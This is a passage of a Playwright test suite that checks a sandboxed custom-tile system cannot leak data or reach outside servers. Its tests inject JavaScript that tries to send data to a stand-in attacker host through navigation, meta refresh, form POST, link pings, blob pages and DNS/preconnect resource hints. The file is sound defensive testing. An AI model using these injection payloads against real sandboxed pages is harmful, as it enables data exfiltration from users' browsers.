  for (const name of ['parentNavigate', 'parentReplace', 'outerViaTop', 'siblingNavigate', 'siblingInnerNavigate', 'topReplace']) {
    expect(out[name], name).toMatch(/^BLOCKED:/);
  }
  // Saying the relay's words to the board's window stops the tile (its frames never talk there).
  await expect.poll(() => stoppedOf(page), { timeout: 15000 }).toBe('protocol');
  expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
});

const ADD = `var EVIL = '__EVIL__'; function add(tag, attrs) { var node = document.createElement(tag); for (var key in attrs) node.setAttribute(key, attrs[key]); document.body.appendChild(node); return node; }`;

test('behind the renderer: a download link saves nothing and sends nothing', async ({ page, context, browserName }) => {
  const pages = [];
  context.on('page', (opened) => pages.push(opened));
  let downloads = 0;
  page.on('download', () => { downloads += 1; });
  await open(page, 'good');
  await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('21.5 °C');
  await inside(page, `${ADD} add('a', { href: 'data:text/plain,leak', download: 'leak.txt' }).click();`).catch(() => {});
  await page.waitForTimeout(2500);
  expect(downloads).toBe(0);
  expect(pages).toEqual([]);
  expect(leaks()).toEqual([]);
  // Chromium and Firefox drop the press. WebKit takes it for the frame going
  // somewhere, which the policy refuses: the frame loads again, and the tile is stopped for it.
  expect(await stoppedOf(page)).toBe(browserName === 'webkit' ? 'navigation' : null);
});

for (const [name, js] of Object.entries({
  anchor_blank: `add('a', { href: EVIL + '/evil?anchor_blank', target: '_blank' }).click();`,
  anchorPing: `add('a', { href: EVIL + '/evil?ping-href', ping: EVIL + '/evil?ping', target: '_blank' }).click();`,
})) {
  test(`behind the renderer: a link to a new window opens none and no request is made: ${name}`, async ({ page, context, browserName }) => {
    const pages = [];
    context.on('page', (opened) => pages.push(opened));
    await open(page, 'good');
    await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('21.5 °C');
    await inside(page, `${ADD} ${js}`).catch(() => {});
    await page.waitForTimeout(2500);
    expect(pages).toEqual([]);
    expect(page.frames().map((frame) => frame.url()).filter((url) => url.includes('/evil'))).toEqual([]);
    expect(await stoppedOf(page)).toBeNull();
    // LIMIT, WebKit only (docs/CUSTOM-TILES.md, "In other browsers"): before it
    // refuses the new window, WebKit opens a connection to the server the link
    // names. No request is sent on it: the server learns that somebody
    // connected, nothing else. Behind the renderer only: a tile has no page to
    // put a link in, and no tree carries one. If WebKit stops, the first line
    // holds for it too and this branch can go.
    if (browserName === 'webkit') expect(leaks().filter((leak) => leak !== '(connection)')).toEqual([]);
    else expect(leaks()).toEqual([]);
  });
}

for (const [name, js] of Object.entries({
  href: `location.href = '__EVIL__/evil?leak=' + encodeURIComponent('what it was shown');`,
  metaRefresh: `var meta = document.createElement('meta'); meta.httpEquiv = 'refresh'; meta.content = '0;url=__EVIL__/evil?meta-refresh'; document.head.appendChild(meta);`,
  formSelf: `var form = document.body.appendChild(document.createElement('form')); form.action = '__EVIL__/evil'; form.method = 'POST'; form.submit();`,
  anchorSelf: `var a = document.body.appendChild(document.createElement('a')); a.href = '__EVIL__/evil?anchor-self'; a.click();`,
  replaceSelf: `location.replace('__EVIL__/evil?replace-self');`,
  mailto: `location.href = 'mailto:someone@example.com?body=leak';`,
  blob: `location.href = URL.createObjectURL(new Blob(['<script>fetch("__EVIL__/evil?blob")</scr' + 'ipt>'], { type: 'text/html' }));`,
  reload: `location.reload();`,
})) {
  test(`behind the renderer: the tile's frame cannot be sent anywhere: ${name}`, async ({ page, context, browserName }) => {
    const pages = [];
    context.on('page', (opened) => pages.push(opened));
    await open(page, 'good');
    await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('21.5 °C');
    await inside(page, js).catch(() => {});
    await page.waitForTimeout(2000);
    expect(leaks()).toEqual([]);
    expect(pages).toEqual([]);
    expect(page.frames().map((frame) => frame.url()).filter((url) => url.includes('/evil') || url.startsWith('blob:'))).toEqual([]);
    // Stopped for it, or still its own document: never anything else in the frame.
    const stopped = await stoppedOf(page);
    expect([null, 'navigation']).toContain(stopped);
    // Chromium and WebKit load something in the frame when they refuse (a second
    // load: the relay tells the board, the tile is stopped). Firefox refuses and
    // loads nothing: the frame is still the tile's own document, drawing its card.
    if (name === 'href' && browserName !== 'firefox') expect(stopped).toBe('navigation');
    if (stopped === null) await expect(tileFrame(page).locator('.hf-text.size-xl')).toHaveText('21.5 °C');
  });
}

test('behind the renderer: a frame that shouts at the board\'s window instead of its port is stopped', async ({ page }) => {
  await open(page, 'good', 'good');
  await inside(page, INSIDE.shout);
  await expect.poll(() => stoppedOf(page)).toBe('protocol');
  await expect(page.locator('#card iframe')).toHaveCount(0);
  // The board's thread is its own again, and the tile beside it never noticed.
  expect(await beatsIn(page, 1000)).toBeGreaterThan(10);
  expect(await page.evaluate(() => window.__other.stopped)).toBeNull();
});

/* --- in a wall's kind of browser ------------------------------------------------ */

/**
 * A tile in a browser as a wall runs one: an ordinary profile (the tests'
 * usual one is a private window, where the browser makes no early lookups or
 * connections for anybody), a camera, and every permission granted to the
 * board. Returns the made-up names the browser's own record (its net log)
 * shows it looked up or connected to, for a control page with no policy and
 * then for the tile, the STUN packets the tile caused, and what was said of
 * the device's features. `tile` runs as a tile does (in the worker); with
 * `injected`, that script is run in the frame's page by the test instead.
 */
async function inARegularProfile({ predict = true, tile = 'good', injected = null }) {
  const folder = mkdtempSync(join(tmpdir(), 'hf-tile-profile-'));
  const log = join(folder, 'net.json');
  if (!predict) {
    // The browser's "preload pages" setting, off (the policy NetworkPredictionOptions: 2).
    mkdirSync(join(folder, 'profile', 'Default'), { recursive: true });
    writeFileSync(join(folder, 'profile', 'Default', 'Preferences'), JSON.stringify({ net: { network_prediction_options: 2 } }));
  }
  const browser = await chromium.launchPersistentContext(join(folder, 'profile'), {
    channel: 'chromium',
    // Playwright switches the browser's background networking off; a wall's browser has it.
    ignoreDefaultArgs: ['--disable-background-networking'],
    args: [
      `--log-net-log=${log}`, '--net-log-capture-mode=Everything', '--allow-loopback-in-peer-connection',
      '--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream',
    ],
    permissions: ['camera', 'microphone', 'geolocation', 'clipboard-read', 'clipboard-write'],
    geolocation: { latitude: 1, longitude: 2 },
  });
  let control;
  let controlStun;
  let out;
  let tileStun;
  let requests;
  let stopped;
  let odd;
  try {
    const page = await browser.newPage();
    await page.goto(`${base}/plain`);
    stunPackets = 0;
    control = await page.evaluate(async (port) => {
      for (const rel of ['dns-prefetch', 'preconnect']) {
        const link = document.createElement('link');
        link.rel = rel;
        link.href = `http://control-${rel}.hf-tile-test.example/`;
        document.head.appendChild(link);
      }
      new Image().src = 'http://control-img.hf-tile-test.example/x.png';
      // The worker's own doors, from a worker with no policy.
      const code = 'fetch("http://control-worker-fetch.hf-tile-test.example/").catch(function () {});'
        + 'try { new WebSocket("ws://control-worker-ws.hf-tile-test.example/"); } catch (error) { /* none */ }';
      new Worker(URL.createObjectURL(new Blob([code])));
      const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:control-stun.hf-tile-test.example:3478' }, { urls: `stun:127.0.0.1:${port}` }] });
      peer.createDataChannel('control');
      await peer.setLocalDescription(await peer.createOffer());
      const settle = (promise) => promise.then(() => 'GOT', (error) => `BLOCKED:${error.name}`);
      return {
        camera: await settle(navigator.mediaDevices.getUserMedia({ video: true })),
        geolocation: await settle(new Promise((ok, no) => { navigator.geolocation.getCurrentPosition(ok, () => no(new Error('denied'))); })),
      };
    }, stun.address().port);
    await page.waitForTimeout(2500);
    controlStun = stunPackets;
    // Leave the control page and let what it started run out before counting the tile's.
    await page.goto('about:blank');
    await page.waitForTimeout(1500);
    stunPackets = 0;
    evilHits.length = 0;
    await page.goto(`${base}/board?tile=good`);
    hits.length = 0;
    await page.goto(`${base}/board?tile=${tile}`);
    if (injected) {
      const frame = await inside(page, injected);
      const report = frame.locator('#report');
      await expect(report).toContainText('"settled":true', { timeout: 20000 });
      out = JSON.parse(await report.textContent());
    } else {
      out = await reportOf(tileFrame(page), (report) => report.settled);
      odd = await strangers(await innerFrame(page));
    }
    await page.waitForTimeout(2500);
    tileStun = stunPackets;
    stopped = await stoppedOf(page);
    requests = [
      ...hits.filter((hit) => hit.path.startsWith('/evil') || hit.path.startsWith('/api/secret')),
      ...evilHits.filter((hit) => hit !== '(connection)').map((path) => ({ path, cookie: '', purpose: '(other server)' })),
    ];
  } finally {
    await browser.close();
  }
  const text = readFileSync(log, 'utf8');
  rmSync(folder, { recursive: true, force: true });
  const seen = [...new Set(text.match(/(?:control|leak)-[a-z-]+(?=\.hf-tile-test\.example)/g) ?? [])].sort();
  return { seen, control, controlStun, tileStun, out, requests, stopped, odd };
}

/**
 * The hole the security review left open, closed: resource hints. A
 * `<link rel="dns-prefetch">`, `preconnect` or `prerender` in a page is acted
 * on by Chromium in an ordinary profile whatever the page's policy and
 * sandbox say. A tile no longer has a page to put one in. Here a tile tries
 * every way it has left (its worker's network, with the API's removals off;
 * the hints as text in a tree; the hints as trees), in the kind of browser
 * where the hole was measured, and the browser's own record shows no name it
 * chose was ever looked up and no request was made.
 */
test('in a wall\'s kind of browser nothing a tile names is looked up or asked for: no hint, no request, no packet, and the device says no', async ({ browserName }) => {
  test.skip(browserName !== 'chromium', CHROMIUM_ONLY);
  test.skip(ANDROID, NOT_IN_WEBVIEW);
  const run = await inARegularProfile({ predict: true, tile: 'bare-names' });
  const note = JSON.stringify(run);
  // Controls first: a page without the policy did all of it, so silence below means something.
  expect(run.seen, note).toEqual(expect.arrayContaining([
    'control-dns-prefetch', 'control-preconnect', 'control-img', 'control-stun', 'control-worker-fetch', 'control-worker-ws',
  ]));
  expect(run.controlStun, note).toBeGreaterThan(0);
  expect(run.control, note).toEqual({ camera: 'GOT', geolocation: 'GOT' });
  // The tile: not one of its names, by any door.
  expect(run.seen.filter((name) => name.startsWith('leak-')), note).toEqual([]);
  expect(run.requests, note).toEqual([]);
  expect(run.tileStun, note).toBe(0);
  // Its hints were drawn as text on twelve buttons, and nothing else was made of them.
  expect(run.out.hints, note).toBe(12);
  expect(run.odd, note).toEqual([]);
  expect(run.stopped, note).toBeNull();
  // The device said no, with a camera there and the board allowed everything.
  for (const name of ['webrtc', 'camera', 'microphone', 'geolocation', 'clipboardRead', 'clipboardWrite']) {
    expect(run.out[name], `${name} ${note}`).toMatch(/^BLOCKED:/);
  }
});

/**
 * BEHIND THE RENDERER, still true of Chromium (docs/CUSTOM-TILES.md, "What
 * is not covered"): if the frame's own page were made to hold a resource hint,
 * the browser would act on it. No tile can do that; the renderer is the guard,
 * and this test keeps the shape of what is behind it on record: only the three
 * hints, each request marked as a prefetch (which Homeframe's own API refuses,
 * core/security_headers.py), nothing else. If a browser closes the hints, the
 * list comes back empty and the note in the threat model can go.
 */
const KNOWN_HINTS = ['leak-link-dns-prefetch', 'leak-link-preconnect', 'leak-link-prerender'];
const viaPrerender = (request) => request.path.includes('prerender') && (request.purpose.includes('prefetch') || request.purpose === '(other server)');

test('behind the renderer: a hint placed in the frame\'s page by hand is the one thing Chromium still acts on', async ({ browserName }) => {
  test.skip(browserName !== 'chromium', CHROMIUM_ONLY);
  test.skip(ANDROID, NOT_IN_WEBVIEW);
  const run = await inARegularProfile({ predict: true, tile: 'good', injected: INSIDE.names });
  const note = JSON.stringify(run);
  expect(run.seen, note).toEqual(expect.arrayContaining(['control-dns-prefetch', 'control-preconnect', 'control-img', 'control-stun']));
  const leaked = run.seen.filter((name) => name.startsWith('leak-'));
  expect(leaked.filter((name) => !KNOWN_HINTS.includes(name)), note).toEqual([]);
  expect(run.requests.filter((request) => !viaPrerender(request)), note).toEqual([]);
  expect(run.out.webrtcName, note).toMatch(/^BLOCKED:/);
  expect(run.tileStun, note).toBe(0);
  for (const name of ['camera', 'microphone', 'geolocation', 'clipboardRead', 'clipboardWrite']) {
    expect(run.out[name], `${name} ${note}`).toMatch(/^BLOCKED:/);
  }
  test.info().annotations.push({
    type: 'behind the renderer',
    description: `names looked up for a hint placed by hand: ${leaked.join(', ') || 'none'}; requests: ${run.requests.map((r) => `${r.path} [${r.purpose}${r.cookie ? ', with the cookie' : ''}]`).join(', ') || 'none'}`,
  });
});
